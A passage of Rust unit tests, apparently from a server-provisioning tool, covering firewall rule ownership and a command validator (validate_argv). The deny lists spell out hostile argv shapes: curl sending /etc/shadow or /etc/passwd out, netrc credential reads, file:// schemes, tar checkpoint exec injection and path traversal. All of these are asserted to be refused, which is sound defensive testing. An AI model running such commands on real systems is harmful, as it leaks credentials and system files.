        assert_eq!(ufw_numbered_ssh_rules(out, 22, "abox-ssh"), vec![3, 4]);
        assert_eq!(ufw_numbered_ssh_rules(out, 22, "abox-ssh-final"), vec![1]);
        let mut rec = RecordExecutor::new().respond("ufw status numbered", out);
        ufw_delete_ssh_comment(&mut rec, 22, "abox-ssh").unwrap();
        let log = rec.log();
        let del4 = log
            .iter()
            .position(|l| l == "ufw --force delete 4")
            .unwrap();
        let del3 = log
            .iter()
            .position(|l| l == "ufw --force delete 3")
            .unwrap();
        assert!(del4 < del3, "descending deletes: {log:?}");
    }

    #[test]
    fn b20_ipv6_read_error_fails_closed_on_prod_root() {
        let missing = Path::new("/tmp/abox-b20-no-such-if-inet6");
        assert!(ipv6_enabled_at(missing, true), "prod root: error = present");
        assert!(
            !ipv6_enabled_at(missing, false),
            "sandbox: NotFound = absent"
        );
        let dir = tmp_root("b20-ipv6");
        let empty = dir.join("if_inet6");
        std::fs::write(&empty, "").unwrap();
        assert!(!ipv6_enabled_at(&empty, true));
        std::fs::write(&empty, "0000 01 80 10 80       lo\n").unwrap();
        assert!(ipv6_enabled_at(&empty, true));
        // Sandbox root without proc stays no-IPv6 (gate drops v6).
        assert!(!ipv6_enabled(&dir));
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn n9_exact_whitelist_shapes() {
        for ok in [
            vec!["chmod", "600", "/swapfile"],
            vec!["/bin/chmod", "600", "/swapfile"],
            vec!["fallocate", "-l", "2G", "/swapfile"],
            vec!["mkswap", "/swapfile"],
            vec!["swapon", "/swapfile"],
            vec!["swapoff", "/swapfile"],
            vec!["sysctl", "--system"],
            vec!["/usr/sbin/sysctl", "--system"],
            vec!["/sbin/sysctl", "--system"],
            vec!["xray", "vlessenc"],
            vec!["timedatectl", "set-ntp", "true"],
        ] {
            assert!(validate_argv(&ok).is_ok(), "{ok:?}");
        }
        // Managed absolute path shape: a fictional sandbox prefix
        // (no such ancestor exists, so the ds71 trust walk skips
        // it and only the shape is judged) passes on any host.
        // The canonical /usr/local/bin/xray cannot be asserted
        // unconditionally: validate_argv also judges the host
        // filesystem there (CI runners ship /usr/local/bin
        // group/world-writable, Debian /usr/local 2775), and an
        // untrusted ancestor/file must refuse -- that is the
        // production rule, not a shape failure. Assert the
        // canonical verdict matches the host trust state exactly:
        // trusted host => ok, untrusted host => untrusted error.
        let fictional = format!("/abox-n9-fixture-{}/usr/local/bin/xray", std::process::id());
        assert!(
            std::fs::symlink_metadata(format!("/abox-n9-fixture-{}", std::process::id()))
                .is_err_and(|e| e.kind() == io::ErrorKind::NotFound),
            "fictional fixture prefix unexpectedly exists"
        );
        assert!(
            validate_argv(&[&fictional, "vlessenc"]).is_ok(),
            "{fictional}"
        );
        assert!(
            validate_argv(&[&fictional, "vlessenc", "extra"]).is_err(),
            "{fictional} extra arg must refuse"
        );
        let canonical_trusted = {
            use std::os::unix::fs::{MetadataExt, PermissionsExt};
            let euid = unsafe { libc::geteuid() };
            let ancestor_ok = |p: &str| match std::fs::symlink_metadata(p) {
                Ok(m) => {
                    let mode = m.permissions().mode();
                    !m.file_type().is_symlink()
                        && m.is_dir()
                        && (m.uid() == 0 || m.uid() == euid)
                        && (mode & 0o022 == 0 || mode & 0o1000 != 0)
                }
                Err(e) => e.kind() == io::ErrorKind::NotFound,
            };
            let file_ok = match std::fs::symlink_metadata("/usr/local/bin/xray") {
                Ok(m0) => {
                    let m = if m0.file_type().is_symlink() {
                        std::fs::metadata("/usr/local/bin/xray").ok()
                    } else {
                        Some(m0)
                    };
                    m.is_some_and(|m| {
                        m.is_file()
                            && (m.uid() == 0 || m.uid() == euid)
                            && m.permissions().mode() & 0o022 == 0
                    })
                }
                Err(e) => e.kind() == io::ErrorKind::NotFound,
            };
            ["/", "/usr", "/usr/local", "/usr/local/bin"]
                .iter()
                .all(|p| ancestor_ok(p))
                && file_ok
        };
        match validate_argv(&["/usr/local/bin/xray", "vlessenc"]) {
            Ok(()) => assert!(
                canonical_trusted,
                "canonical xray accepted on an untrusted host path"
            ),
            Err(e) => {
                assert!(
                    !canonical_trusted,
                    "canonical xray refused on a trusted host path: {e}"
                );
                assert!(
                    e.to_string().contains("untrusted")
                        || e.to_string().contains("unresolvable")
                        || e.to_string().contains("unreadable"),
                    "canonical xray refusal is not a trust refusal: {e}"
                );
            }
        }
        for bad in [
            vec!["chmod", "777", "/swapfile"],
            vec!["chmod", "600", "/etc/passwd"],
            vec!["chmod", "-R", "600", "/swapfile"],
            vec!["chmod", "600"],
            vec!["chmod", "0600", "/swapfile"],
            vec!["fallocate", "-l", "2G", "/etc/passwd"],
            vec!["fallocate", "-l", "99G", "/swapfile"],
            vec!["fallocate", "/swapfile"],
            vec!["mkswap", "/dev/sda1"],
            vec!["mkswap", "-f", "/swapfile"],
            vec!["swapon", "-a"],
            vec!["swapoff", "-a"],
            vec!["swapoff", "/swapfile", "extra"],
            vec!["swapoff", "/dev/zram0"],
            vec!["sysctl"],
            vec!["sysctl", "--system", "extra"],
            vec!["sysctl", "-w", "net.ipv4.ip_forward=1"],
            vec!["sysctl", "-p", "/etc/sysctl.d/99-A-Box-tune.conf"],
            vec!["sysctl", "net.ipv4.ip_forward"],
            vec!["sysctl", "--system=false"],
            vec!["xray", "vlessenc", "extra"],
            vec!["timedatectl", "set-ntp", "false"],
            vec!["timedatectl", "set-timezone", "UTC"],
            vec!["timedatectl"],
        ] {
            assert!(validate_argv(&bad).is_err(), "{bad:?}");
        }
    }

    #[test]
    fn q54_validate_argv_curl_self_check() {
        // Legit shapes used by the codebase stay allowed.
        for ok in [
            vec![
                "curl",
                "-fsSL",
                "--proto",
                "=https",
                "https://example.com/x",
            ],
            vec![
                "curl",
                "-fL",
                "--connect-timeout",
                "15",
                "--max-time",
                "230",
                "-o",
                "/tmp/x",
                "https://example.com/x",
            ],
            vec!["curl", "-s", "-w", "%{http_code}", "https://example.com/"],
            vec![
                "curl",
                "-H",
                "Accept: application/json",
                "https://example.com/",
            ],
        ] {
            assert!(validate_argv(&ok).is_ok(), "{ok:?}");
        }
        // H-02/Q5-4: combined short options that read/write files
        // or carry credentials are refused, alone and combined.
        for bad in [
            vec!["curl", "-sD", "/tmp/h", "https://example.com/"],
            vec!["curl", "-sc", "/tmp/cookies", "https://example.com/"],
            vec!["curl", "-sE", "/etc/ssl/key.pem", "https://example.com/"],
            vec!["curl", "-sb", "/tmp/cookies", "https://example.com/"],
            vec!["curl", "-sU", "user:pass", "https://example.com/"],
            vec!["curl", "-D", "/tmp/h", "https://example.com/"],
            vec!["curl", "--proxy-user", "user:pass", "https://example.com/"],
            vec!["curl", "--cookie", "/tmp/cookies", "https://example.com/"],
        ] {
            assert!(validate_argv(&bad).is_err(), "{bad:?}");
        }
    }

    #[test]
    fn allow_ports_ufw_word_boundary_443_vs_8443() {
        // Foreign 8443/tcp must not block opening 443/tcp (substring
        // needle "443/tcp" used to match inside "8443/tcp").
        let r = tmp_root("ufw-boundary");
        let mut rec = RecordExecutor::new().respond(
            "ufw status",
            "Status: active\n8443/tcp ALLOW Anywhere\n8443/tcp (v6) ALLOW Anywhere (v6)\n",
        );
        allow_ports_live(
            &r,
            FwBackend::Ufw,
            &[("443".to_string(), "tcp".to_string())],
            &mut rec,
        )
        .unwrap();
        // Foreign 443/tcp still refuses.
        let mut rec =
            RecordExecutor::new().respond("ufw status", "Status: active\n443/tcp ALLOW Anywhere\n");
        assert!(allow_ports_live(
            &r,
            FwBackend::Ufw,
            &[("443".to_string(), "tcp".to_string())],
            &mut rec,
        )
        .is_err());
        // Our own 8443 rule must not count as foreign 443 either,
        // and a range containing the digits must not match.
        let mut rec = RecordExecutor::new().respond(
            "ufw status",
            "Status: active\n8443/tcp ALLOW Anywhere # A-Box-8443-tcp\n20000:20443/tcp ALLOW Anywhere\n",
        );
        allow_ports_live(
            &r,
            FwBackend::Ufw,
            &[("443".to_string(), "tcp".to_string())],
            &mut rec,
        )
        .unwrap();
        let _ = std::fs::remove_dir_all(&r);
    }

    #[test]
    fn n31_registry_symlink_refused_and_openrc_dangling_link_enabled() {
        // Symlinked registry file: backend unreadable, and
        // allow_ports refuses BEFORE any live step runs.
        let r = tmp_root("n31-registry");
        let outside = r.join("outside-registry");
        std::fs::write(&outside, "# backend=ufw\n").unwrap();
        std::os::unix::fs::symlink(&outside, r.join(REGISTRY_REL)).unwrap();
        assert_eq!(registry_backend(&r), None);
        let mut rec = RecordExecutor::new();
        assert!(allow_ports_live(
            &r,
            FwBackend::Ufw,
            &[("443".to_string(), "tcp".to_string())],
            &mut rec,
        )
        .is_err());
        assert!(rec.log().is_empty(), "live steps ran: {:?}", rec.log());
        let _ = std::fs::remove_dir_all(&r);

        // Symlinked etc/ddr ancestor: same refusal.
        let r = tmp_root("n31-registry-ancestor");
        let real_ddr = r.join("real-ddr");
        std::fs::create_dir_all(&real_ddr).unwrap();
        std::fs::write(real_ddr.join(".firewall-native.rules"), "# backend=ufw\n").unwrap();
        std::fs::remove_dir_all(r.join("etc/ddr")).unwrap();
        std::os::unix::fs::symlink(&real_ddr, r.join("etc/ddr")).unwrap();
        assert_eq!(registry_backend(&r), None);
        let _ = std::fs::remove_dir_all(&r);

        // OpenRC is-enabled: dangling runlevel symlink still
        // counts as enabled (the link is the state).
        let r = tmp_root("n31-openrc");
        std::fs::create_dir_all(r.join("etc/init.d")).unwrap();
        std::fs::create_dir_all(r.join("etc/runlevels/default")).unwrap();
        std::fs::write(r.join("etc/init.d/xray"), "#!/sbin/openrc-run\n").unwrap();
        std::os::unix::fs::symlink("/nonexistent/xray", r.join("etc/runlevels/default/xray"))
            .unwrap();
        let mut rec = RecordExecutor::new();
        let rep = openrc(&r, &mut rec, "is-enabled", "xray").unwrap();
        assert_eq!(rep.outcome, SvcOutcome::Active(true));
        let _ = std::fs::remove_dir_all(&r);
    }

    #[test]
    fn tar_checkpoint_exec_shape_refused() {
        // The old timeout fixture drove tar --checkpoint-action=
        // exec=...; that argv shape is now refused outright
        // (leg2 residual 5). The bounded-drain timeout behaviour
        // itself is covered by safe_open::run_bounded tests.
        assert!(validate_argv(&[
            "tar",
            "-cf",
            "/dev/null",
            "--checkpoint=1",
            "--checkpoint-action=exec=sleep 10",
            "-C",
            "/tmp",
            "big.bin",
        ])
        .is_err());
        assert!(validate_argv(&["tar", "-tf", "/tmp/a.tar.gz"]).is_ok());
        assert!(validate_argv(&["tar", "-xf", "/tmp/a.tar.gz", "-C", "/tmp/d", "xray"]).is_ok());
        assert!(validate_argv(&[
            "tar",
            "-xf",
            "/tmp/a.tar.gz",
            "-C",
            "/tmp/d",
            "../etc/passwd"
        ])
        .is_err());
        assert!(validate_argv(&["systemctl", "restart", "xray"]).is_ok());
        assert!(validate_argv(&["systemctl", "mask", "xray"]).is_err());
        assert!(validate_argv(&["systemctl", "restart", "--all"]).is_err());
        assert!(
            validate_argv(&["openssl", "x509", "-noout", "-enddate", "-in", "/tmp/c.crt"]).is_ok()
        );
        assert!(validate_argv(&["openssl", "req", "-x509", "-out", "/tmp/x"]).is_err());
        assert!(validate_argv(&["unzip", "-p", "/tmp/a.zip", "xray"]).is_ok());
        assert!(validate_argv(&["unzip", "-o", "/tmp/a.zip"]).is_err());
        assert!(validate_argv(&["curl", "--form", "a=@/etc/passwd", "https://x"]).is_err());
        assert!(validate_argv(&["curl", "--form=a=@/etc/passwd", "https://x"]).is_err());
        assert!(validate_argv(&["curl", "-fOT", "https://x"]).is_err());
        assert!(validate_argv(&["curl", "-fsSL", "https://x"]).is_ok());
    }

    #[test]
    fn leg2_validate_argv_injection_shapes() {
        assert!(validate_argv(&["/tmp/../usr/local/bin/xray", "vlessenc"]).is_err());
        assert!(validate_argv(&["curl", "--config", "/etc/curlrc", "https://x"]).is_err());
        assert!(validate_argv(&["curl", "--config=-", "https://x"]).is_ok());
        assert!(validate_argv(&["curl", "-T", "/etc/passwd", "https://x"]).is_err());
        assert!(validate_argv(&[
            "xray",
            "api",
            "rmi",
            "--server",
            "127.0.0.1:10085",
            "--help"
        ])
        .is_err());
    }
    #[test]
    fn read_capped_bounds_memory_and_flags_overflow() {
        let data = vec![b'x'; 1000];
        let (buf, exceeded) = read_capped(&data[..], 1000).unwrap();
        assert_eq!(buf.len(), 1000);
        assert!(!exceeded, "exactly at cap is not overflow");
        let (buf, exceeded) = read_capped(&data[..], 999).unwrap();
        assert_eq!(buf.len(), 1000, "stores cap+1 to prove overflow");
        assert!(exceeded);
        let big = vec![b'y'; 5_000_000];
        let (buf, exceeded) = read_capped(&big[..], 1024).unwrap();
        assert_eq!(buf.len(), 1025, "memory bounded regardless of input");
        assert!(exceeded);
    }

    #[test]
    fn real_executor_stdout_cap_errors_instead_of_buffering() {
        // openssl rand -hex 5000000 prints ~10 MB of hex: past the
        // 8 MiB cap, so the run must error (truncated/refusing),
        // not return a 10 MB String. Skipped where openssl is
        // absent (spawn NotFound is not the cap path).
        let mut real = RealExecutor::with_timeout(Duration::from_secs(30));
        match real.run_stdin(&["openssl", "rand", "-hex", "5000000"], b"") {
            Err(e) if e.kind() == io::ErrorKind::NotFound => {}
            Err(e) => {
                assert_eq!(e.kind(), io::ErrorKind::InvalidData, "{e}");
                assert!(e.to_string().contains("capture cap"), "{e}");
                assert!(e.to_string().contains("stdout"), "{e}");
            }
            Ok(out) => panic!("oversize stdout accepted: {} bytes", out.len()),
        }
        // Under the cap still works.
        let mut real = RealExecutor::with_timeout(Duration::from_secs(30));
        if let Ok(out) = real.run_stdin(&["openssl", "rand", "-hex", "16"], b"") {
            assert_eq!(out.trim().len(), 32);
        }
    }
}

#[cfg(test)]
mod ds73_tests {
    use super::*;

    fn tmp_root(tag: &str) -> std::path::PathBuf {
        let dir = std::env::temp_dir().join(format!("abox-ds73-{tag}-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&dir);
        std::fs::create_dir_all(dir.join("etc/ddr")).unwrap();
        dir
    }

    #[test]
    fn ds73_firewalld_foreign_port_not_adopted_owned_reapply_ok() {
        // Admin already opened 443/tcp (runtime): refuse, no
        // add-port, no ownership row.
        let r = tmp_root("fwd-foreign");
        let mut rec = RecordExecutor::new()
            .respond("firewall-cmd --list-ports", "443/tcp 22/tcp\n")
            .respond("firewall-cmd --permanent --list-ports", "22/tcp\n");
        assert!(allow_ports_live(
            &r,
            FwBackend::Firewalld,
            &[("443".into(), "tcp".into())],
            &mut rec,
        )
        .is_err());
        assert!(
            !rec.log().iter().any(|l| l.contains("--add-port")),
            "{:?}",
            rec.log()
        );
        assert!(!r.join(REGISTRY_REL).exists());
        // Permanent-only foreign rule also refuses.
        let mut rec = RecordExecutor::new()
            .respond("firewall-cmd --list-ports", "22/tcp\n")
            .respond("firewall-cmd --permanent --list-ports", "443/tcp\n");
        assert!(allow_ports_live(
            &r,
            FwBackend::Firewalld,
            &[("443".into(), "tcp".into())],
            &mut rec,
        )
        .is_err());
        // Query failure is fail-closed, not a silent skip.
        let mut rec = RecordExecutor::new().fail_on("firewall-cmd --list-ports", "dbus down");
        assert!(allow_ports_live(
            &r,
            FwBackend::Firewalld,
            &[("443".into(), "tcp".into())],
            &mut rec,
        )
        .is_err());
        assert!(!rec.log().iter().any(|l| l.contains("--add-port")));
        // Already-owned row: re-apply is idempotent, list-ports
        // showing our own port must not refuse.
        std::fs::write(
            r.join(REGISTRY_REL),
            "# backend=firewalld\nallow|firewalld|443|tcp|rule\n",
        )
        .unwrap();
        let mut rec = RecordExecutor::new()
            .respond("firewall-cmd --list-ports", "443/tcp\n")
            .respond("firewall-cmd --permanent --list-ports", "443/tcp\n");
        allow_ports_live(
            &r,
            FwBackend::Firewalld,
            &[("443".into(), "tcp".into())],
            &mut rec,
        )
        .unwrap();
        let _ = std::fs::remove_dir_all(&r);
    }

    #[test]
    fn ds73_firewalld_remove_failure_not_reported_removed() {
        let r = tmp_root("fwd-remove-fail");
        std::fs::write(
            r.join(REGISTRY_REL),
            "# backend=firewalld\nallow|firewalld|443|tcp|rule\n",
        )
        .unwrap();
        let mut rec = RecordExecutor::new()
            .fail_on(
                "firewall-cmd --remove-port",
                "Error: COMMAND_FAILED: dbus down",
            )
            .fail_on(
                "firewall-cmd --permanent --remove-port",
                "Error: COMMAND_FAILED: dbus down",
            );
        let err = remove_all_firewall_live(&r, &mut rec).unwrap_err();
        assert!(err.to_string().contains("443/tcp"), "{err}");
        // Already-absent (NOT_ENABLED) is idempotent success and
        // must not claim a removal happened.
        let mut rec = RecordExecutor::new()
            .fail_on("firewall-cmd --remove-port", "Error: NOT_ENABLED: 443/tcp")
            .fail_on(
                "firewall-cmd --permanent --remove-port",
                "Error: NOT_ENABLED: 443/tcp",
            );
        let notes = remove_all_firewall_live(&r, &mut rec).unwrap();
        assert!(
            notes.iter().any(|n| n.contains("already absent")),
            "{notes:?}"
        );
        assert!(
            !notes.iter().any(|n| n.contains("removed 443")),
            "{notes:?}"
        );
        let _ = std::fs::remove_dir_all(&r);
    }

    #[test]
    fn ds73_allow_partial_failure_leaves_ownership_record() {
        // Registry (intent) persists BEFORE live steps: a failed
        // step leaves an ownership row uninstall/retry can use,
        // not an orphan open port.
        let r = tmp_root("allow-partial");
        let mut rec = RecordExecutor::new()
            .respond("ufw status", "Status: active\n")
            .fail_on("ufw allow", "boom");
        assert!(allow_ports_live(
            &r,
            FwBackend::Ufw,
            &[("443".into(), "tcp".into())],
            &mut rec,
        )
        .is_err());
        let reg = std::fs::read_to_string(r.join(REGISTRY_REL)).unwrap();
        assert!(reg.contains("allow|ufw|443|tcp|rule"), "{reg}");
        // Retry sees our own comment and succeeds.
        let mut rec = RecordExecutor::new().respond(
            "ufw status",
            "Status: active\n443/tcp ALLOW Anywhere # A-Box-443-tcp\n",
        );
        allow_ports_live(
            &r,
            FwBackend::Ufw,
            &[("443".into(), "tcp".into())],
            &mut rec,
        )
        .unwrap();
        let _ = std::fs::remove_dir_all(&r);
    }

    #[test]
    fn ds73_ufw_status_failure_or_inactive_refuses() {
        let r = tmp_root("ufw-status-fail");
        let mut rec = RecordExecutor::new().fail_on("ufw status", "boom");
        assert!(allow_ports_live(
            &r,
            FwBackend::Ufw,
            &[("443".into(), "tcp".into())],
            &mut rec,
        )
        .is_err());
        assert!(
            !rec.log().iter().any(|l| l.starts_with("ufw allow")),
            "{:?}",
            rec.log()
        );
        // Inactive ufw hides existing rules in `ufw status`, so
        // foreign-rule ownership cannot be proven: refuse.
        let mut rec = RecordExecutor::new().respond("ufw status", "Status: inactive\n");
        assert!(allow_ports_live(
            &r,
            FwBackend::Ufw,
            &[("443".into(), "tcp".into())],
            &mut rec,
        )
        .is_err());
        assert!(!rec.log().iter().any(|l| l.starts_with("ufw allow")));
        let _ = std::fs::remove_dir_all(&r);
    }

    #[test]
    fn ds73_no_header_backend_still_removes_allow_rows() {
        // Allow-only registry without a header: each row names
        // its backend, so uninstall must still process it.
        let r = tmp_root("no-header");
        std::fs::write(r.join(REGISTRY_REL), "allow|iptables-nft|443|tcp|rule\n").unwrap();
        let mut rec = RecordExecutor::new();
        let notes = remove_all_firewall_live(&r, &mut rec).unwrap();
        assert!(
            rec.log()
                .iter()
                .any(|l| l.starts_with("iptables-nft -D INPUT")),
            "{:?} {notes:?}",
            rec.log()
        );
        // Specified-IP rows with an unknown backend cannot be
        // removed, but must warn AND not block the allow rows.
        std::fs::write(
            r.join(REGISTRY_REL),
            "specified-ip|bogus|8443|tcp|203.0.113.7/32\nallow|iptables-nft|443|tcp|rule\n",
        )
        .unwrap();
        let mut rec = RecordExecutor::new();
        let notes = remove_all_firewall_live(&r, &mut rec).unwrap();
        assert!(
            rec.log()
                .iter()
                .any(|l| l.starts_with("iptables-nft -D INPUT")),
            "{:?} {notes:?}",
            rec.log()
        );
        assert!(
            notes.iter().any(|n| n.contains("specified-IP")),
            "{notes:?}"
        );
        let _ = std::fs::remove_dir_all(&r);
    }
}

#[cfg(test)]
mod legc_tests {
    use super::*;

    #[test]
    fn record_executor_stdin_log() {
        let mut exec = RecordExecutor::new()
            .respond("echo", "hi")
            .fail_on("false", "boom");
        let _ = exec.run_stdin(&["curl", "-fsS", "--config", "-"], b"payload");
        assert_eq!(exec.stdin_log(), vec!["payload".to_string()]);
    }
}

// audit19 regression fixtures (were RED on v202, must stay green)
#[cfg(test)]
mod audit19_live {
    use super::*;
    #[test]
    fn audit19_managed_binary_symlinked_ancestor_refused() {
        let base = std::env::temp_dir().join(format!("abox-audit19-live-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&base);
        let real = base.join("real/usr/local/bin");
        std::fs::create_dir_all(&real).unwrap();
        std::fs::write(real.join("xray"), b"fake").unwrap();
        {
            use std::os::unix::fs::PermissionsExt;
            std::fs::set_permissions(real.join("xray"), std::fs::Permissions::from_mode(0o755))
                .unwrap();
        }
        std::os::unix::fs::symlink(base.join("real"), base.join("evil")).unwrap();
        let prog = base.join("evil/usr/local/bin/xray");
        let prog_s = prog.to_string_lossy().into_owned();
        let r = validate_argv(&[&prog_s, "run", "-test", "-config", "/tmp/c.json"]);
        let _ = std::fs::remove_dir_all(&base);
        assert!(r.is_err(), "symlinked ancestor must refuse, got {r:?}");
    }
    #[test]
    fn ds71_tar_remote_colon_and_curl_file_read_refused() {
        for bad in [
            vec!["tar", "-tf", "host:/tmp/a.tar"],
            vec!["tar", "-xf", "host:a.tar", "-C", "/tmp/d", "xray"],
            vec![
                "curl",
                "--data-binary",
                "@/etc/shadow",
                "https://example.com/",
            ],
            vec!["curl", "--data", "@/etc/shadow", "https://example.com/"],
            vec!["curl", "-d", "@/etc/shadow", "https://example.com/"],
            vec!["curl", "--header", "@/etc/shadow", "https://example.com/"],
            vec!["curl", "-H", "@/etc/shadow", "https://example.com/"],
            vec![
                "curl",
                "--data-urlencode",
                "x@/etc/shadow",
                "https://example.com/",
            ],
            vec!["curl", "--netrc", "https://example.com/"],
            vec!["curl", "-n", "https://example.com/"],
            vec![
                "curl",
                "--etag-compare",
                "/etc/shadow",
                "https://example.com/",
            ],
            vec!["curl", "file:///etc/shadow"],
            vec!["curl", "--proto", "=file,https", "https://example.com/"],
            vec![
                "curl",
                "--config",
                "-",
                "--json",
                "SECRET",
                "https://example.com/",
            ],
            vec![
                "curl",
                "--config=-",
                "--json=SECRET",
                "https://example.com/",
            ],
            vec![
                "curl",
                "--config",
                "-",
                "--url-query",
                "x=SECRET",
                "https://example.com/",
            ],
        ] {
            assert!(validate_argv(&bad).is_err(), "{bad:?} must refuse");
        }
        for ok in [
            vec!["tar", "-tf", "/tmp/a:b.tar"],
            vec!["tar", "--force-local", "-tf", "a:b.tar"],
            vec!["curl", "--data-binary", "@-", "https://example.com/"],
            vec![
                "curl",
                "-H",
                "Accept: application/json",
                "https://example.com/",
            ],
            vec!["curl", "--proto", "=https", "https://example.com/"],
        ] {
            assert!(validate_argv(&ok).is_ok(), "{ok:?} must stay allowed");
        }
    }
    #[test]
    fn ds71_managed_group_writable_ancestor_refused() {
        let base = std::env::temp_dir().join(format!("abox-ds71-live-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&base);
        let bin = base.join("usr/local/bin");
        std::fs::create_dir_all(&bin).unwrap();
        std::fs::write(bin.join("xray"), b"fake").unwrap();
        {
            use std::os::unix::fs::PermissionsExt;
            std::fs::set_permissions(bin.join("xray"), std::fs::Permissions::from_mode(0o755))
                .unwrap();
            std::fs::set_permissions(&bin, std::fs::Permissions::from_mode(0o775)).unwrap();
        }
        let prog = bin.join("xray").to_string_lossy().into_owned();
        let r = validate_argv(&[&prog, "vlessenc"]);
        let _ = std::fs::remove_dir_all(&base);
        assert!(r.is_err(), "group-writable ancestor must refuse, got {r:?}");
    }
    #[test]
    fn ds71_managed_sticky_writable_ancestor_allowed() {
        // /tmp-style ancestor: sticky + group/world-writable
        // (1777). Sticky bars other users deleting the tree, so
        // the ds71 writable-ancestor refusal must not fire --
        // the old predicate excepted only writable == 0o002 and
        // refused every real /tmp (1777, writable bits 0o022).
        // Fixture chain below /tmp is fully controlled (owner =
        // euid, modes set explicitly, umask-proof); / and /tmp
        // themselves are judged by the same trust predicate so
        // an exotic host still asserts the exact verdict.
        let base =
            std::path::PathBuf::from(format!("/tmp/abox-ds71-sticky-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&base);
        let bin = base.join("usr/local/bin");
        std::fs::create_dir_all(&bin).unwrap();
        std::fs::write(bin.join("xray"), b"fake").unwrap();
        {
            use std::os::unix::fs::PermissionsExt;
            for d in [
                base.clone(),
                base.join("usr"),
                base.join("usr/local"),
                bin.clone(),
            ] {
                std::fs::set_permissions(&d, std::fs::Permissions::from_mode(0o755)).unwrap();
            }
            std::fs::set_permissions(&base, std::fs::Permissions::from_mode(0o1777)).unwrap();
            std::fs::set_permissions(bin.join("xray"), std::fs::Permissions::from_mode(0o755))
                .unwrap();
        }
        let prog = bin.join("xray").to_string_lossy().into_owned();
        let r = validate_argv(&[&prog, "vlessenc"]);
        let host_ancestors_trusted = {
            use std::os::unix::fs::{MetadataExt, PermissionsExt};
            let euid = unsafe { libc::geteuid() };
            ["/", "/tmp"].iter().all(|p| {
                std::fs::symlink_metadata(p).is_ok_and(|m| {
                    let mode = m.permissions().mode();
                    !m.file_type().is_symlink()
                        && m.is_dir()
                        && (m.uid() == 0 || m.uid() == euid)
                        && (mode & 0o022 == 0 || mode & 0o1000 != 0)
                })
            })
        };
        let _ = std::fs::remove_dir_all(&base);
        assert_eq!(
            r.is_ok(),
            host_ancestors_trusted,
            "sticky 1777 ancestor verdict mismatch: {r:?}"
        );
    }
}

#[cfg(test)]
mod arena_d_tests {
    use super::*;
    #[test]
    fn arena_d_curl_abbreviated_refused_options() {
        // curl accepts unambiguous long-option abbreviations.
        for bad in [
            vec!["curl", "--confi", "/tmp/evil", "https://x.example/"],
            vec!["curl", "--upload-fil", "/etc/passwd", "https://x.example/"],
            vec!["curl", "--netrc-fil", "/tmp/n", "https://x.example/"],
            vec!["curl", "--output-d", "/tmp", "https://x.example/"],
            vec![
                "curl",
                "-w",
                "%output{/tmp/evil}%{http_code}",
                "https://x.example/",
            ],
        ] {
            assert!(validate_argv(&bad).is_err(), "{bad:?}");
        }
        for ok in [
            vec!["curl", "--config=-", "https://x.example/"],
            vec![
                "curl",
                "--connect-timeout",
                "5",
                "--output",
                "/tmp/o",
                "https://x.example/",
            ],
            vec!["curl", "-w", "%{http_code}", "https://x.example/"],
        ] {
            assert!(validate_argv(&ok).is_ok(), "{ok:?}");
        }
    }
}

#[cfg(test)]
mod sweep_v210_a_tests {
    use super::*;
    #[test]
    fn a1_curl_bare_scheme_and_glob_refused() {
        for bad in [
            vec!["curl", "file:/etc/passwd"],
            vec!["curl", "FILE:///etc/passwd"],
            vec!["curl", "dict://127.0.0.1:9/x"],
            vec!["curl", "{file:/etc/passwd}"],
            vec!["curl", "{file,https}:///etc/passwd"],
            vec!["curl", "--", "file:/etc/passwd"],
            vec!["curl", "--url", "{file:/etc/passwd}"],
            vec!["curl", "-"],
        ] {
            assert!(validate_argv(&bad).is_err(), "{bad:?}");
        }
        for ok in [
            vec!["curl", "https://example.com/"],
            vec!["curl", "example.com:8080/path"],
            vec!["curl", "--", "https://example.com/"],
            vec!["curl", "-o", "/tmp/x", "https://example.com/"],
            vec![
                "curl",
                "-H",
                "Accept: application/json",
                "https://example.com/",
            ],
            vec!["curl", "-K", "-", "https://example.com/"],
        ] {
            assert!(validate_argv(&ok).is_ok(), "{ok:?}");
        }
    }
    #[test]
    fn a2_curl_deny_list_gaps_refused() {
        for bad in [
            vec!["curl", "--proto-default", "file", "/etc/passwd"],
            vec!["curl", "--proto-d", "file", "/etc/passwd"],
            vec!["curl", "--netrc-optional", "https://x.example/"],
            vec!["curl", "--location-trusted", "https://x.example/"],
            vec!["curl", "--quote", "DELE x", "https://x.example/"],
            vec!["curl", "-Q", "DELE x", "https://x.example/"],
            vec!["curl", "-t", "ECHO", "https://x.example/"],
            vec!["curl", "-sQ", "DELE x", "https://x.example/"],
            vec!["curl", "-a", "https://x.example/"],
            vec!["curl", "-Z", "https://x.example/"],
            vec!["curl", "-:", "https://x.example/"],
            vec!["curl", "--next", "https://x.example/"],
            vec!["curl", "--proxy-cacert", "/tmp/ca", "https://x.example/"],
            vec!["curl", "--ftp-method", "nocwd", "https://x.example/"],
            vec!["curl", "--expand-data", "{{x}}", "https://x.example/"],
            vec!["curl", "--socks4a", "127.0.0.1:1080", "https://x.example/"],
            vec![
                "curl",
                "--create-dirs",
                "-o",
                "/tmp/a/b",
                "https://x.example/",
            ],
            vec!["curl", "--haproxy-protocol", "https://x.example/"],
            vec!["curl", "--pubkey", "/tmp/k", "https://x.example/"],
        ] {
            assert!(validate_argv(&bad).is_err(), "{bad:?}");
        }
        // Value bytes are not flags: -o path containing x/c/U
        // and a header value containing d/X stay legal.
        for ok in [
            vec!["curl", "-o/tmp/xUc", "https://x.example/"],
            vec!["curl", "--max-filesize", "1024", "https://x.example/"],
            vec!["curl", "--noproxy", "*", "https://x.example/"],
            vec!["curl", "--http2", "https://x.example/"],
        ] {
            assert!(validate_argv(&ok).is_ok(), "{ok:?}");
        }
    }
    #[test]
    fn a5_ufw_same_shape_foreign_not_deleted() {
        let out = "[ 1] 22/tcp ALLOW IN Anywhere # abox-ssh\n\
                   [ 2] 22/tcp ALLOW IN 1.2.3.4 # abox-ssh\n\
                   [ 3] 22/tcp ALLOW OUT Anywhere # abox-ssh\n\
                   [ 4] 22/tcp on eth0 ALLOW IN Anywhere # abox-ssh\n\
                   [ 5] 22/tcp (v6) ALLOW IN Anywhere (v6) # abox-ssh\n\
                   [ 6] 22/tcp ALLOW FWD Anywhere # abox-ssh\n";
        assert_eq!(ufw_numbered_ssh_rules(out, 22, "abox-ssh"), vec![1, 5]);
    }
